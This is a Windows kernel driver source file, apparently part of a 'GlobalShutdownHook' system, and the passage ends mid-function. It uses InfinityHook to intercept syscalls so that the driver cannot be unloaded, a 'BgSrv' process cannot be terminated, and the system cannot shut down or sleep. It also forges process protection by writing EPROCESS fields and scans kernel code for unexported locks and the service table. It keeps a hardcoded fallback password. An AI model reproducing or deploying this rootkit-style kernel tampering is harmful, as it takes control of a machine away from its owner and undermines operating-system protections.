/*
 * Auxiliary.sys - InfinityHook 系统调用拦截驱动
 * 基于 zhutingxf/InfinityHookPro 最小改动嵌入
 *
 * 拦截目标:
 *   - NtUnloadDriver: 阻止卸载驱动
 *   - NtTerminateProcess: 阻止终止 BgSrv 进程
 *   - NtShutdownSystem: 阻止关机
 *   - NtInitiatePowerAction: 阻止关机/休眠
 */

#pragma warning(disable : 4201 4819 4311 4302)

#include "hook.hpp"
#include "imports.hpp"
#include "Auxiliary.h"
#include "hde/hde64.h"

/* ============================================================
 *  全局变量
 * ============================================================ */

/* 原始 syscall 函数指针 */
static volatile LONG g_UnloadStage = 0;
static VOID RecordUnloadStage(LONG Stage)
{
    g_UnloadStage = Stage;
    RtlWriteRegistryValue(RTL_REGISTRY_ABSOLUTE,
        L"\\Registry\\Machine\\SOFTWARE\\GlobalShutdownHook",
        L"AuxiliaryDriverUnloadStage", REG_DWORD, &Stage, sizeof(Stage));
}
static PVOID g_OriginalNtUnloadDriver = NULL;
static PVOID g_OriginalNtTerminateProcess = NULL;
static PVOID g_OriginalNtShutdownSystem = NULL;
static PVOID g_OriginalNtInitiatePowerAction = NULL;

/* syscall 函数地址 (用于在 InfinityCallback 中识别) */
static PVOID g_pNtUnloadDriver = NULL;
static PVOID g_pNtTerminateProcess = NULL;
static PVOID g_pNtShutdownSystem = NULL;
static PVOID g_pNtInitiatePowerAction = NULL;

/* 状态 */
static volatile LONG g_BlockedCount = 0;
static HANDLE g_BgSrvPid = NULL;
static volatile bool g_Quitting = false;

/* Password gate for destructive Auxiliary operations (SET_QUITTING / ARM_SHUTDOWN).
 * The authoritative password hash lives in GlobalShutdownHook.sys and is mirrored
 * to HKLM\SOFTWARE\GlobalShutdownHook\PasswordHash. */
#define AUX_FNV1A_64_OFFSET 0xcbf29ce484222325ULL
#define AUX_FNV1A_64_PRIME  0x100000001b3ULL
static ULONG64 AuxHashPassword(PCWSTR Password)
{
    ULONG64 hash = AUX_FNV1A_64_OFFSET;
    if (!Password) return 0;
    while (Password[0] != 0) {
        PUCHAR bytes = (PUCHAR)Password;
        for (int i = 0; i < (int)sizeof(WCHAR); i++) {
            hash ^= bytes[i];
            hash *= AUX_FNV1A_64_PRIME;
        }
        Password++;
    }
    if (hash == 0) hash = 1;
    return hash;
}

static ULONG64 AuxGetSharedPasswordHash(VOID)
{
    ULONG64 value = 0xFFFFFFFFFFFFFFFFULL;
    ULONG64 defaultValue = 0xFFFFFFFFFFFFFFFFULL;
    RTL_QUERY_REGISTRY_TABLE table[2];
    NTSTATUS status;
    RtlZeroMemory(table, sizeof(table));
    table[0].Flags = RTL_QUERY_REGISTRY_DIRECT;
    table[0].Name = L"PasswordHash";
    table[0].EntryContext = &value;
    table[0].DefaultType = REG_QWORD;
    table[0].DefaultData = &defaultValue;
    table[0].DefaultLength = sizeof(defaultValue);
    status = RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE,
                                    L"\\Registry\\Machine\\SOFTWARE\\GlobalShutdownHook",
                                    table, NULL, NULL);
    if (!NT_SUCCESS(status) || value == 0xFFFFFFFFFFFFFFFFULL) {
#ifdef NDEBUG
        return AuxHashPassword(L"FuckingShit");
#else
        return 0;
#endif
    }
    return value;
}

static BOOLEAN AuxValidatePassword(PVOID Buffer, ULONG Length)
{
    PCWSTR password = (PCWSTR)Buffer;
    ULONG chars;
    BOOLEAN terminated = FALSE;
    ULONG64 expected;
    if (!Buffer || Length < sizeof(WCHAR)) return FALSE;
    chars = Length / sizeof(WCHAR);
    if (chars > 64) chars = 64;
    for (ULONG i = 0; i < chars; i++) {
        if (password[i] == 0) {
            terminated = TRUE;
            break;
        }
    }
    if (!terminated) return FALSE;
    expected = AuxGetSharedPasswordHash();
    if (expected == 0) return FALSE;
    return AuxHashPassword(password) == expected;
}
static PDEVICE_OBJECT g_DeviceObject = NULL;
static UNICODE_STRING g_DosDeviceName;

/* 关机放行 (shutdown_now trampoline, issue #5)
 * 客户端在调用 ZwShutdownSystem 前先 ARM 本驱动，Fake 函数在时间窗内放行一次。 */
static volatile LONG g_ShutdownPassthrough = 0; /* 剩余放行次数 */
static LONGLONG g_ShutdownArmTime = 0;          /* KeQueryInterruptTime(), 100ns */
#define AUX_ARM_TIMEOUT_NS (10LL * 1000 * 1000 * 1000) /* 10 秒 */

/* 是否使用 syscall 号匹配 (当 MmGetSystemRoutineAddress 解析失败时启用) */
static bool g_UseSyscallIndex = false;
static ULONG g_SyscallUnload = 0;
static ULONG g_SyscallTerminate = 0;
static ULONG g_SyscallShutdown = 0;
static ULONG g_SyscallPowerAction = 0;

/* 从 nt-per-syscall.json 提取的跨版本 syscall 查找表 */
typedef struct _AUX_SYSCALL_ENTRY
{
    ULONG Build;
    ULONG Unload;
    ULONG Terminate;
    ULONG Shutdown;
    ULONG PowerAction;
} AUX_SYSCALL_ENTRY;

static const AUX_SYSCALL_ENTRY g_AuxSyscallTable[] = {
    {10240, 425, 44, 408, 241},
    {10586, 428, 44, 411, 243},
    {14393, 434, 44, 417, 245},
    {15063, 440, 44, 423, 248},
    {16299, 444, 44, 426, 249},
    {17134, 446, 44, 428, 250},
    {17763, 447, 44, 429, 251},
    {18362, 448, 44, 430, 252},
    {18363, 448, 44, 430, 252},
    {19041, 454, 44, 436, 257},
    {19042, 454, 44, 436, 257},
    {19043, 454, 44, 436, 257},
    {19044, 456, 44, 438, 258},
    {19045, 456, 44, 438, 258},
    {20348, 462, 44, 444, 262},
    {22000, 466, 44, 447, 263},
    {22621, 470, 44, 451, 264},
    {22631, 470, 44, 451, 264},
    {26100, 473, 44, 454, 266},
};
static const ULONG g_AuxSyscallTableCount = 19;

/* 根据 build number 查找 syscall 号 (向下取整) */
static bool AuxLookupSyscallNumbers(ULONG buildNumber)
{
    const AUX_SYSCALL_ENTRY *best = NULL;
    for (ULONG i = 0; i < g_AuxSyscallTableCount; i++)
    {
        if (g_AuxSyscallTable[i].Build <= buildNumber)
        {
            best = &g_AuxSyscallTable[i];
        }
        else
        {
            break;
        }
    }
    if (!best)
        return false;
    g_SyscallUnload = best->Unload;
    g_SyscallTerminate = best->Terminate;
    g_SyscallShutdown = best->Shutdown;
    g_SyscallPowerAction = best->PowerAction;
    DbgPrintEx(0, 0, "[Auxiliary] Syscall lookup for build %lu: Unload=%lu Terminate=%lu Shutdown=%lu PowerAction=%lu\n",
               buildNumber, g_SyscallUnload, g_SyscallTerminate, g_SyscallShutdown, g_SyscallPowerAction);
    return true;
}

/* ============================================================
 *  syscall 函数类型定义
 * ============================================================ */

typedef NTSTATUS(NTAPI *NtUnloadDriver_t)(PUNICODE_STRING DriverServiceName);
typedef NTSTATUS(NTAPI *NtTerminateProcess_t)(HANDLE ProcessHandle, NTSTATUS ExitStatus);
typedef NTSTATUS(NTAPI *NtShutdownSystem_t)(ULONG ShutdownAction);
typedef NTSTATUS(NTAPI *NtInitiatePowerAction_t)(
    POWER_ACTION Action,
    SYSTEM_POWER_STATE MinSystemState,
    ULONG Flags,
    BOOLEAN Asynchronous);

/* ============================================================
 *  假的 syscall 函数 (拦截逻辑)
 * ============================================================ */

/* 自定义宽字符串子串查找（不依赖 CRT wcsstr，内核安全） */
static PWCHAR AuxFindSubstring(PWCHAR str, PWCHAR search)
{
    if (!str || !search || !*search)
        return str;
    for (; *str; str++)
    {
        PWCHAR s1 = str, s2 = search;
        while (*s1 && *s2 && (*s1 == *s2))
        {
            s1++;
            s2++;
        }
        if (!*s2)
            return str;
    }
    return NULL;
}

/* ============================================================
 *  PPL 保护 (issue #4: 原为 stub，现直接从内核实现)
 *  从 PsIsProtectedProcess 机器码解析 Protection 字段偏移，
 *  直接写入目标 EPROCESS 的 Protection/SignatureLevel/
 *  SectionSignatureLevel，不再依赖外部 PPLcontrol.exe。
 * ============================================================ */

/* Signing-level constants (values from PPLcontrol Utils.h). */
#ifndef SE_SIGNING_LEVEL_UNCHECKED
#define SE_SIGNING_LEVEL_UNCHECKED        0x00
#define SE_SIGNING_LEVEL_AUTHENTICODE     0x04
#define SE_SIGNING_LEVEL_STORE            0x06
#define SE_SIGNING_LEVEL_ANTIMALWARE      0x07
#define SE_SIGNING_LEVEL_MICROSOFT        0x08
#define SE_SIGNING_LEVEL_DYNAMIC_CODEGEN  0x0B
#define SE_SIGNING_LEVEL_WINDOWS          0x0C
#define SE_SIGNING_LEVEL_WINDOWS_TCB      0x0E
#endif

static LONG g_OffsetProtection = -1;

/* issue #7: PPLcontrol OffsetFinder method - the routines read a BYTE field
 * (8A 81 mov al / 0F B6 81 movzx encodings), both carry the displacement at
 * +2, so read the WORD there instead of guessing instruction patterns. */
static LONG AuxReadRoutineWord(PCWSTR RoutineName, ULONG ByteOffset)
{
    UNICODE_STRING routineName;
    RtlInitUnicodeString(&routineName, RoutineName);
    PUCHAR pFunc = (PUCHAR)MmGetSystemRoutineAddress(&routineName);
    if (!pFunc)
        return -1;
    USHORT value = *(PUSHORT)(pFunc + ByteOffset);
    if (value > 0x0FFF)
        return -1;
    return (LONG)value;
}

static LONG AuxFindProtectionOffset(void)
{
    LONG offsetA = AuxReadRoutineWord(L"PsIsProtectedProcess", 2);
    LONG offsetB = AuxReadRoutineWord(L"PsIsProtectedProcessLight", 2);
    if (offsetA < 0 || offsetA != offsetB)
        return -1;
    return offsetA;
}

static LONG AuxFindActiveProcessLinksOffset(void)
{
    LONG pidOffset = AuxReadRoutineWord(L"PsGetProcessId", 3);
    if (pidOffset < 0)
        return -1;
    return pidOffset + (LONG)sizeof(HANDLE);
}

typedef VOID (NTAPI *AUX_ACQUIRE_PUSH_LOCK_EXCLUSIVE_EX)(PVOID PushLock, ULONG_PTR Flags);
typedef VOID (NTAPI *AUX_RELEASE_PUSH_LOCK_EXCLUSIVE_EX)(PVOID PushLock, ULONG_PTR Flags);

static PVOID g_PspActiveProcessLock = NULL;
static AUX_ACQUIRE_PUSH_LOCK_EXCLUSIVE_EX g_AcquirePushLockExclusive = NULL;
static AUX_RELEASE_PUSH_LOCK_EXCLUSIVE_EX g_ReleasePushLockExclusive = NULL;
static ULONG_PTR g_LockCandidate1 = 0;
static ULONG_PTR g_LockCandidate2 = 0;
static ULONG g_LockCandidateCount = 0;
static ULONGLONG g_LockValueAtInit = 0;
static ULONG_PTR g_NtBase = 0;
static ULONG g_NtSize = 0;
static ULONG g_RawLeaCount = 0;
static ULONG_PTR g_RawLea1 = 0;
static ULONG_PTR g_RawLea2 = 0;
static ULONG g_RawLea1Flags = 0;
static ULONG g_RawLea2Flags = 0;
static ULONGLONG g_FunctionBytes[8] = {};
static ULONG_PTR g_PsNextProcessAddress = 0;
static ULONG_PTR g_PsNextProcessExAddress = 0;
static ULONG_PTR g_PsNextProcessThreadAddress = 0;
static ULONG g_ResolveStage = 0;
static ULONG_PTR g_NtNextProcessAddress = 0;
static ULONG g_NtNextLeaCount = 0;
static ULONG_PTR g_NtNextLea[8] = {};
static ULONG g_NtNextLeaFlags[8] = {};
static ULONG g_NtNextCallCount = 0;
static ULONG_PTR g_NtNextCalls[8] = {};
static ULONGLONG g_NtNextBytes[16] = {};
static AUX_ACQUIRE_PUSH_LOCK_EXCLUSIVE_EX g_AcquirePushLockShared = NULL;
static AUX_RELEASE_PUSH_LOCK_EXCLUSIVE_EX g_ReleasePushLockShared = NULL;
static ULONGLONG g_ServiceFnBytes[8] = {};
static ULONG_PTR g_ServiceFnCall1 = 0;
static ULONG_PTR g_ServiceFnCall2 = 0;
static ULONG_PTR g_ServiceCand3 = 0;
static ULONG g_ServiceSectionRva = 0;
static ULONG g_ServiceSectionChars = 0;
static ULONG g_ServiceRaw0 = 0;
static ULONG g_ServiceRaw1 = 0;
static ULONG g_ServiceRaw2 = 0;
static ULONG g_ServiceRaw3 = 0;
static ULONG_PTR g_ServiceTable = 0;
static ULONG g_ServiceEntryRaw = 0;
static ULONG_PTR g_ServiceCand1 = 0;
static ULONG_PTR g_ServiceCand2 = 0;
static ULONG g_ServiceCandFlags = 0;
static ULONG g_ServiceScanLeaCount = 0;
static ULONG_PTR g_ServiceScanLea1 = 0;
static ULONG_PTR g_ServiceScanLea2 = 0;
static ULONG g_ServiceScanLea1Flags = 0;
static ULONG g_ServiceScanLea2Flags = 0;

static BOOLEAN AuxGetNtoskrnlRange(PULONG_PTR Base, PULONG Size)
{
    ULONG length = 0;
    NTSTATUS status = ZwQuerySystemInformation(SystemModuleInformation, &length, 0, &length);
    if (!length)
        return FALSE;
    PSYSTEM_MODULE_INFORMATION modules = (PSYSTEM_MODULE_INFORMATION)ExAllocatePoolWithTag(
        NonPagedPool, length, 'AuxL');
    if (!modules)
        return FALSE;

    BOOLEAN found = FALSE;
    status = ZwQuerySystemInformation(SystemModuleInformation, modules, length, 0);
    if (NT_SUCCESS(status) && modules->ulModuleCount > 0)
    {
        PSYSTEM_MODULE_INFORMATION_ENTRY entry = &modules->Modules[0];
        if (entry->Base && entry->Size)
        {
            *Base = (ULONG_PTR)entry->Base;
            *Size = entry->Size;
            found = TRUE;
        }
    }
    ExFreePoolWithTag(modules, 'AuxL');
    return found;
}

static BOOLEAN AuxIsWritableImageAddress(ULONG_PTR NtBase, ULONG NtSize, ULONG_PTR Address)
{
    if (Address < NtBase || Address >= NtBase + NtSize)
        return FALSE;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)NtBase;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE)
        return FALSE;
    PIMAGE_NT_HEADERS64 nt = (PIMAGE_NT_HEADERS64)(NtBase + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE)
        return FALSE;
    PIMAGE_SECTION_HEADER sections = IMAGE_FIRST_SECTION(nt);
    for (USHORT i = 0; i < nt->FileHeader.NumberOfSections; i++)
    {
        ULONG_PTR sectionStart = NtBase + sections[i].VirtualAddress;
        ULONG_PTR sectionEnd = sectionStart + sections[i].Misc.VirtualSize;
        if (Address >= sectionStart && Address < sectionEnd)
            return (sections[i].Characteristics & IMAGE_SCN_MEM_WRITE) != 0;
    }
    return FALSE;
}

static BOOLEAN AuxIsExecutableImageAddress(ULONG_PTR NtBase, ULONG NtSize, ULONG_PTR Address)
{
    if (Address < NtBase || Address >= NtBase + NtSize)
        return FALSE;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)NtBase;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE)
        return FALSE;
    PIMAGE_NT_HEADERS64 nt = (PIMAGE_NT_HEADERS64)(NtBase + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE)
        return FALSE;
    PIMAGE_SECTION_HEADER sections = IMAGE_FIRST_SECTION(nt);
    for (USHORT i = 0; i < nt->FileHeader.NumberOfSections; i++)
    {
        ULONG_PTR sectionStart = NtBase + sections[i].VirtualAddress;
        ULONG_PTR sectionEnd = sectionStart + sections[i].Misc.VirtualSize;
        if (Address >= sectionStart && Address < sectionEnd)
            return (sections[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
    }
    return FALSE;
}

/* PsActiveProcessHead is a doubly-linked LIST_ENTRY. Push-lock values are
 * either small counts or wait-block pointers carrying state in the low bits.
 * Reject self-consistent LIST_ENTRY heads so a busy lock cannot be mistaken
 * for the process list head and vice versa. */
static BOOLEAN AuxLooksLikeListHead(PVOID Target)
{
    BOOLEAN result = TRUE;
    __try
    {
        PLIST_ENTRY entry = (PLIST_ENTRY)Target;
        ULONG_PTR flink = (ULONG_PTR)entry->Flink;
        if ((flink >> 48) != 0xFFFF || (flink & 0x7) != 0)
        {
            result = FALSE;
        }
        else
        {
            result = (((PLIST_ENTRY)flink)->Blink == entry);
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER)
    {
        result = TRUE;
    }
    return result;
}

/* On builds where PsGetNextProcess is not exported, the NtGetNextProcess export
 * is a kernel syscall thunk whose service index indexes KiServiceTable. Resolve
 * that service function and scan it for the push lock passed to the acquire API. */
static PVOID AuxScanLockInFunction(PUCHAR fn, ULONG_PTR ntBase, ULONG ntSize, ULONG* outLeaCount)
{
    PVOID lastLea = NULL;
    PVOID firstCandidate = NULL;
    ULONG count = 0;
    ULONG_PTR firstCall = 0;
    ULONG_PTR secondCall = 0;
    PUCHAR scan = fn;
    ULONG scanLen = 1024;
    for (ULONG pass = 0; pass < 2; pass++)
    {
        for (ULONG offset = 0; offset < scanLen;)
        {
            hde64s ins;
            if (!hde64_disasm(scan + offset, &ins) || ins.len == 0)
                break;
            if (ins.opcode == 0x8D && ins.modrm_mod == 0 && ins.modrm_rm == 5 && (ins.flags & F_DISP32))
            {
                PVOID target = (PVOID)(scan + offset + ins.len + (LONG)ins.disp.disp32);
                ULONG_PTR address = (ULONG_PTR)target;
                if (AuxIsWritableImageAddress(ntBase, ntSize, address) && (address & 7) == 0)
                {
                    ULONG flags = 0;
                    if (address >= ntBase && address < ntBase + ntSize) flags |= 1;
                    if (AuxIsWritableImageAddress(ntBase, ntSize, address)) flags |= 2;
                    if ((address & 7) == 0) flags |= 4;
                    if (count == 0) { g_ServiceScanLea1 = address; g_ServiceScanLea1Flags = flags; }
                    else if (count == 1) { g_ServiceScanLea2 = address; g_ServiceScanLea2Flags = flags; }
                    count++;
                    lastLea = target;
                    if (!firstCandidate && !AuxLooksLikeListHead(target))
                        firstCandidate = target;
                }
            }
            else if ((ins.opcode == 0xE8 || ins.opcode == 0xE9) && (ins.flags & F_RELATIVE))
            {
                ULONG_PTR target = (ULONG_PTR)(scan + offset + ins.len + (LONG)ins.imm.imm32);
                if (AuxIsExecutableImageAddress(ntBase, ntSize, target))
                {
                    if (!firstCall) firstCall = target;
                    else if (!secondCall && target != firstCall) secondCall = target;
                    if (pass == 0 && ins.opcode == 0xE8 && lastLea &&
                        (target == (ULONG_PTR)g_AcquirePushLockExclusive ||
                         target == (ULONG_PTR)g_AcquirePushLockShared ||
                         target == (ULONG_PTR)g_ReleasePushLockExclusive ||
                         target == (ULONG_PTR)g_ReleasePushLockShared))
                    {
                        g_ServiceFnCall1 = firstCall;
                        g_ServiceFnCall2 = secondCall;
                        *outLeaCount = count;
                        return lastLea;
                    }
                }
            }
            offset += ins.len;
        }
        if (firstCandidate || !firstCall || firstCall == (ULONG_PTR)fn)
            break;
        /* Follow the first direct branch/call target (syscall service entries
         * may be jump/call stubs on recent Server builds). */
        scan = (PUCHAR)firstCall;
        scanLen = 512;
    }
    g_ServiceFnCall1 = firstCall;
    g_ServiceFnCall2 = secondCall;
    *outLeaCount = count;
    return firstCandidate;
}
/* Locate KiServiceTable without relying on KeServiceDescriptorTable export:
 * scan read-only image sections for a table whose consecutive 32-bit entries
 * resolve to executable kernel addresses under the Win10+ relative-offset
 * encodings. Formula 1: table + (LONG)raw; formula 2: table + (LONG)(raw>>4);
 * formula 3: table + (LONG)(raw & ~0xF). */
static PVOID AuxFindServiceTableFunction(ULONG_PTR ntBase, ULONG ntSize, ULONG Index)
{
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)ntBase;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE)
        return NULL;
    PIMAGE_NT_HEADERS64 nt = (PIMAGE_NT_HEADERS64)(ntBase + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE)
        return NULL;
    PIMAGE_SECTION_HEADER sections = IMAGE_FIRST_SECTION(nt);
    static const ULONG probeIndices[12] = {0, 1, 2, 3, 4, 5, 6, 7, 0x10, 0x20, 0xFC, 0xFD};
    for (USHORT si = 0; si < nt->FileHeader.NumberOfSections; si++)
    {
        if (!(sections[si].Characteristics & IMAGE_SCN_MEM_READ))
            continue;
        if (sections[si].Characteristics & IMAGE_SCN_MEM_EXECUTE)
            continue;
        ULONG_PTR base = ntBase + sections[si].VirtualAddress;
        ULONG size = sections[si].Misc.VirtualSize;
        if (size < 0x1000)
            continue;
        for (ULONG off = 0; off + 0x400 < size; off += 4)
        {
            PULONG table = (PULONG)(base + off);
            ULONG raw = table[Index];
            ULONG_PTR c1 = (ULONG_PTR)table + (LONG)raw;
            ULONG_PTR c2 = (ULONG_PTR)table + (LONG)(raw >> 4);
            ULONG_PTR c3 = (ULONG_PTR)table + (LONG)(raw & ~0xFU);
            ULONG formula = 0;
            for (ULONG f = 1; f <= 3; f++)
            {
                ULONG_PTR c = f == 1 ? c1 : (f == 2 ? c2 : c3);
                if (!AuxIsExecutableImageAddress(ntBase, ntSize, c))
                    continue;
                BOOLEAN allValid = TRUE;
                for (ULONG k = 0; k < 12; k++)
                {
                    ULONG r = table[probeIndices[k]];
                    ULONG_PTR t = f == 1 ? (ULONG_PTR)table + (LONG)r :
                                  (f == 2 ? (ULONG_PTR)table + (LONG)(r >> 4) :
                                            (ULONG_PTR)table + (LONG)(r & ~0xFU));
                    if (!AuxIsExecutableImageAddress(ntBase, ntSize, t)) { allValid = FALSE; break; }
                }
                if (allValid) { formula = f; break; }
            }
            if (formula)
            {
                g_ServiceTable = (ULONG_PTR)table;
                g_ServiceEntryRaw = raw;
                g_ServiceCand1 = c1;
                g_ServiceCand2 = c2;
                g_ServiceCand3 = c3;
                g_ServiceCandFlags = 0x10 + formula;
                g_ServiceSectionRva = sections[si].VirtualAddress;
                g_ServiceSectionChars = sections[si].Characteristics;
                g_ServiceRaw0 = table[0];
                g_ServiceRaw1 = table[1];
                g_ServiceRaw2 = table[2];
                g_ServiceRaw3 = table[3];
                return (PVOID)(formula == 1 ? c1 : (formula == 2 ? c2 : c3));
            }
        }
    }
    return NULL;
}

static PVOID AuxResolveLockViaServiceTable(ULONG_PTR ntBase, ULONG ntSize, PVOID* outShared)
{
    UNICODE_STRING name;
    PVOID fn = AuxFindServiceTableFunction(ntBase, ntSize, 0xFC);
    if (!fn)
    {
        /* Fall back to an exported descriptor if a build provides one. */
        RtlInitUnicodeString(&name, L"KeServiceDescriptorTable");
        PUCHAR desc = (PUCHAR)MmGetSystemRoutineAddress(&name);
        if (desc)
        {
            ULONG_PTR table = *(PULONG_PTR)desc;
            if (table)
            {
                ULONG raw = ((PULONG)table)[0xFC];
                g_ServiceTable = table;
                g_ServiceEntryRaw = raw;
                g_ServiceCand1 = table + (LONG)raw;
                g_ServiceCand2 = table + (LONG)(raw >> 4);
                if (AuxIsExecutableImageAddress(ntBase, ntSize, g_ServiceCand1)) { fn = (PVOID)g_ServiceCand1; g_ServiceCandFlags = 1; }
                else if (AuxIsExecutableImageAddress(ntBase, ntSize, g_ServiceCand2)) { fn = (PVOID)g_ServiceCand2; g_ServiceCandFlags = 2; }
            }
        }
    }
    if (!fn)
    {
        DbgPrintEx(0, 0, "[Auxiliary] Service table candidate invalid raw=%X c1=%p c2=%p\n",
                   g_ServiceEntryRaw, (PVOID)g_ServiceCand1, (PVOID)g_ServiceCand2);
        return NULL;
    }
    for (ULONG i = 0; i < 8; i++)
        g_ServiceFnBytes[i] = *(volatile ULONGLONG*)((PUCHAR)fn + i * 8);
    RtlInitUnicodeString(&name, L"ExAcquirePushLockSharedEx");
    g_AcquirePushLockShared = (AUX_ACQUIRE_PUSH_LOCK_EXCLUSIVE_EX)MmGetSystemRoutineAddress(&name);
    RtlInitUnicodeString(&name, L"ExReleasePushLockSharedEx");
    g_ReleasePushLockShared = (AUX_RELEASE_PUSH_LOCK_EXCLUSIVE_EX)MmGetSystemRoutineAddress(&name);
    ULONG leaCount = 0;
    PVOID lock = AuxScanLockInFunction((PUCHAR)fn, ntBase, ntSize, &leaCount);
    g_ServiceScanLeaCount = leaCount;
    DbgPrintEx(0, 0, "[Auxiliary] Service fn=%p flags=%lu lock=%p leas=%lu\n",
               fn, g_ServiceCandFlags, lock, leaCount);
    (void)outShared;
    return lock;
}

/* PspActiveProcessLock is not exported, but PsGetNextProcess uses it around
 * every ActiveProcessLinks traversal. Resolve the lock address from the
 * function's RIP-relative LEA operands in writable kernel data instead of
 * hard-coding a kernel offset. */
static PVOID AuxFindPspActiveProcessLock(void)
{
    ULONG_PTR ntBase = 0;
    ULONG ntSize = 0;
    if (!AuxGetNtoskrnlRange(&ntBase, &ntSize))
        return NULL;
    g_NtBase = ntBase;
    g_NtSize = ntSize;

    g_ResolveStage = 1;
    UNICODE_STRING routineName;
    RtlInitUnicodeString(&routineName, L"PsGetNextProcess");
    PUCHAR fn = (PUCHAR)MmGetSystemRoutineAddress(&routineName);
    g_PsNextProcessAddress = (ULONG_PTR)fn;
    if (!fn)
    {
        g_ResolveStage = 2;
        RtlInitUnicodeString(&routineName, L"PsGetNextProcessEx");
        g_PsNextProcessExAddress = (ULONG_PTR)MmGetSystemRoutineAddress(&routineName);
        RtlInitUnicodeString(&routineName, L"PsGetNextProcessThread");
        g_PsNextProcessThreadAddress = (ULONG_PTR)MmGetSystemRoutineAddress(&routineName);
        /* Server 2022 does not export PsGetNextProcess; inspect the exported
         * NtGetNextProcess/ZwGetNextProcess wrapper for lock references/calls. */
        RtlInitUnicodeString(&routineName, L"NtGetNextProcess");
        PUCHAR ntNext = (PUCHAR)MmGetSystemRoutineAddress(&routineName);
        if (!ntNext)
        {
            RtlInitUnicodeString(&routineName, L"ZwGetNextProcess");
            ntNext = (PUCHAR)MmGetSystemRoutineAddress(&routineName);
        }
        g_NtNextProcessAddress = (ULONG_PTR)ntNext;
        if (ntNext)
        {
            for (ULONG i = 0; i < 16; i++)
                g_NtNextBytes[i] = *(volatile ULONGLONG*)(ntNext + i * 8);
            for (ULONG offset = 0; offset < 256;)
            {
                hde64s ins;
                if (!hde64_disasm(ntNext + offset, &ins) || ins.len == 0)
                    break;
                if (ins.opcode == 0x8D && ins.modrm_mod == 0 && ins.modrm_rm == 5 &&
                    (ins.flags & F_DISP32))
                {
                    ULONG_PTR target = (ULONG_PTR)(ntNext + offset + ins.len + (LONG)ins.disp.disp32);
                    if (g_NtNextLeaCount < 8)
                    {
                        ULONG flags = 0;
                        if (target >= ntBase && target < ntBase + ntSize) flags |= 1;
                        if (AuxIsWritableImageAddress(ntBase, ntSize, target)) flags |= 2;
                        if ((target & 7) == 0) flags |= 4;
                        g_NtNextLea[g_NtNextLeaCount] = target;
                        g_NtNextLeaFlags[g_NtNextLeaCount] = flags;
                        g_NtNextLeaCount++;
                    }
                }
                else if (ins.opcode == 0xE8 && (ins.flags & F_RELATIVE))
                {
                    ULONG_PTR target = (ULONG_PTR)(ntNext + offset + ins.len + (LONG)ins.imm.imm32);
                    if (g_NtNextCallCount < 8)
                        g_NtNextCalls[g_NtNextCallCount++] = target;
                }
                offset += ins.len;
            }
        }
        PVOID serviceLock = AuxResolveLockViaServiceTable(ntBase, ntSize, NULL);
        if (serviceLock)
        {
            g_ResolveStage = 4;
            g_LockValueAtInit = *(volatile ULONGLONG*)serviceLock;
            return serviceLock;
        }
        return NULL;
    }
    g_ResolveStage = 3;
    for (ULONG i = 0; i < 8; i++)
        g_FunctionBytes[i] = *(volatile ULONGLONG*)(fn + i * 8);

    PVOID candidate = NULL;
    for (ULONG offset = 0; offset < 192;)
    {
        hde64s instruction;
        if (!hde64_disasm(fn + offset, &instruction) || instruction.len == 0)
            break;
        if (instruction.opcode == 0x8D &&
            instruction.modrm_mod == 0 && instruction.modrm_rm == 5 &&
            (instruction.flags & F_DISP32))
        {
            PVOID target = (PVOID)((PUCHAR)fn + offset + instruction.len +
                                   (LONG)instruction.disp.disp32);
            ULONG_PTR address = (ULONG_PTR)target;
            ULONG flags = 0;
            if (address >= ntBase && address < ntBase + ntSize) flags |= 1;
            if (AuxIsWritableImageAddress(ntBase, ntSize, address)) flags |= 2;
            if ((address & (sizeof(ULONG_PTR) - 1)) == 0) flags |= 4;
            if (g_RawLeaCount == 0) { g_RawLea1 = address; g_RawLea1Flags = flags; }
            else if (g_RawLeaCount == 1) { g_RawLea2 = address; g_RawLea2Flags = flags; }
            g_RawLeaCount++;
            if (AuxIsWritableImageAddress(ntBase, ntSize, address) &&
                (address & (sizeof(ULONG_PTR) - 1)) == 0)
            {
                if (g_LockCandidateCount == 0)
                    g_LockCandidate1 = address;
                else if (g_LockCandidateCount == 1)
                    g_LockCandidate2 = address;
                g_LockCandidateCount++;

                if (!AuxLooksLikeListHead(target))
                {
                    if (!candidate)
                    {
                        candidate = target;
                        g_LockValueAtInit = *(volatile ULONGLONG*)target;
                    }
                    else if (candidate == target)
                    {
                        /* Same lock referenced by acquire and release paths. */
                    }
                }
            }
        }
        offset += instruction.len;
    }
    if (!candidate)
    {
        DbgPrintEx(0, 0, "[Auxiliary] PspActiveProcessLock resolution failed (candidates=%lu c1=%p c2=%p)\n",
                   g_LockCandidateCount, (PVOID)g_LockCandidate1, (PVOID)g_LockCandidate2);
        return NULL;
    }
    return candidate;
}

static BOOLEAN AuxInitActiveProcessLock(VOID)
{
    UNICODE_STRING acquireName = RTL_CONSTANT_STRING(L"ExAcquirePushLockExclusiveEx");
    UNICODE_STRING releaseName = RTL_CONSTANT_STRING(L"ExReleasePushLockExclusiveEx");
    g_AcquirePushLockExclusive =
        (AUX_ACQUIRE_PUSH_LOCK_EXCLUSIVE_EX)MmGetSystemRoutineAddress(&acquireName);
    g_ReleasePushLockExclusive =
        (AUX_RELEASE_PUSH_LOCK_EXCLUSIVE_EX)MmGetSystemRoutineAddress(&releaseName);
    if (!g_AcquirePushLockExclusive || !g_ReleasePushLockExclusive)
    {
        DbgPrintEx(0, 0, "[Auxiliary] Push-lock APIs unavailable\n");
        return FALSE;
    }
    g_PspActiveProcessLock = AuxFindPspActiveProcessLock();
    RtlCreateRegistryKey(RTL_REGISTRY_ABSOLUTE, L"\\Registry\\Machine\\SOFTWARE\\GlobalShutdownHook");
    if (g_PspActiveProcessLock)
    {
        ULONGLONG lockAddress = (ULONGLONG)g_PspActiveProcessLock;
        ULONGLONG lockValue = *(volatile ULONGLONG*)g_PspActiveProcessLock;
